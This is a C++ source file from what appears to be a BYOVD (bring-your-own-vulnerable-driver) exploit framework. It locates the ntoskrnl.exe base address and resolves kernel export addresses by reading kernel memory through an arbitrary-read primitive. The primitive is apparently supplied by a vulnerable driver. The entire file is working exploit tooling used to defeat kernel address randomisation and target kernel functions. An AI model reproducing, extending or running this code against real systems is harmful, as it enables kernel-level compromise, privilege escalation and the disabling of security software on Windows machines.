// nt.cpp — NT kernel symbol resolver.
// Locates ntoskrnl.exe and resolves named exports via the arbitrary-read primitive.

#include "primitive.hpp"
#include <windows.h>
#include <psapi.h>      // EnumDeviceDrivers
#include <winternl.h>   // SYSTEM_MODULE_INFORMATION
#include <vector>
#include <string>
#include <unordered_map>
#include <iostream>

#pragma comment(lib, "psapi.lib")

namespace byovd {
namespace nt {

// Locate ntoskrnl base using NtQuerySystemInformation(SystemModuleInformation).
// Falls back to EnumDeviceDrivers if NtQSI is unavailable.
// Verifies the found address by reading the MZ header through the primitive.
uint64_t find_ntoskrnl_base(IPrimitive& prim) {
    // --- Method 1: NtQuerySystemInformation ---
    using NtQSI_t = NTSTATUS(NTAPI*)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = reinterpret_cast<NtQSI_t>(
        GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                       "NtQuerySystemInformation"));

    if (NtQSI) {
        ULONG size = 0;
        NtQSI(11 /*SystemModuleInformation*/, nullptr, 0, &size);
        std::vector<uint8_t> buf(size + 4096);
        if (NT_SUCCESS(NtQSI(11, buf.data(), static_cast<ULONG>(buf.size()), &size))) {
            // RTL_PROCESS_MODULES: first ULONG is count, then array of RTL_PROCESS_MODULE_INFORMATION
            ULONG count = *reinterpret_cast<ULONG*>(buf.data());
            uint8_t* entry = buf.data() + sizeof(ULONG);
            // Each entry is 284 bytes: PVOID Section, PVOID MappedBase, PVOID ImageBase, ...
            struct ModInfo { PVOID section, mapped, image; ULONG size, flags, index, rank, load; char name[256]; };
            for (ULONG i = 0; i < count; ++i, entry += sizeof(ModInfo)) {
                auto* mod = reinterpret_cast<ModInfo*>(entry);
                uint64_t base = reinterpret_cast<uint64_t>(mod->image);
                // Verify via primitive
                uint16_t mz{};
                if (prim.read_kernel(base, &mz, 2) && mz == 0x5A4D)
                    return base;
            }
        }
    }

    // --- Method 2: EnumDeviceDrivers fallback ---
    LPVOID bases[1024]{};
    DWORD needed{};
    if (EnumDeviceDrivers(bases, sizeof(bases), &needed)) {
        DWORD count = needed / sizeof(LPVOID);
        for (DWORD i = 0; i < count; ++i) {
            uint64_t base = reinterpret_cast<uint64_t>(bases[i]);
            uint16_t mz{};
            if (prim.read_kernel(base, &mz, 2) && mz == 0x5A4D)
                return base;
        }
    }

    return 0;
}

// Walk export directory of kernel module at `kbase`, return name→RVA map.
std::unordered_map<std::string, uint32_t>
enumerate_exports(IPrimitive& prim, uint64_t kbase) {
    std::unordered_map<std::string, uint32_t> exports;

    IMAGE_DOS_HEADER dos{};
    if (!prim.read_kernel(kbase, &dos, sizeof(dos)) ||
        dos.e_magic != IMAGE_DOS_SIGNATURE) return exports;

    IMAGE_NT_HEADERS64 nt{};
    if (!prim.read_kernel(kbase + dos.e_lfanew, &nt, sizeof(nt)) ||
        nt.Signature != IMAGE_NT_SIGNATURE) return exports;

    auto& edc = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!edc.VirtualAddress) return exports;

    IMAGE_EXPORT_DIRECTORY ed{};
    if (!prim.read_kernel(kbase + edc.VirtualAddress, &ed, sizeof(ed))) return exports;

    std::vector<uint32_t> name_rvas(ed.NumberOfNames);
    std::vector<uint16_t> ordinals(ed.NumberOfNames);
    std::vector<uint32_t> func_rvas(ed.NumberOfFunctions);

    if (!prim.read_kernel(kbase + ed.AddressOfNames,
                          name_rvas.data(), ed.NumberOfNames * 4)) return exports;
    if (!prim.read_kernel(kbase + ed.AddressOfNameOrdinals,
                          ordinals.data(), ed.NumberOfNames * 2)) return exports;
    if (!prim.read_kernel(kbase + ed.AddressOfFunctions,
                          func_rvas.data(), ed.NumberOfFunctions * 4)) return exports;

    for (uint32_t i = 0; i < ed.NumberOfNames; ++i) {
        char name[256]{};
        prim.read_kernel(kbase + name_rvas[i], name, sizeof(name) - 1);
        if (ordinals[i] < ed.NumberOfFunctions)
            exports[name] = func_rvas[ordinals[i]];
    }

    std::cout << "[nt] Resolved " << exports.size()
              << " exports from 0x" << std::hex << kbase << std::dec << "\n";
    return exports;
}

// Resolve a single export by name; returns kernel VA or 0.
uint64_t resolve(IPrimitive& prim, uint64_t kbase, const std::string& name) {
    auto map = enumerate_exports(prim, kbase);
    auto it = map.find(name);
    return it != map.end() ? (kbase + it->second) : 0;
}

} // namespace nt
} // namespace byovd
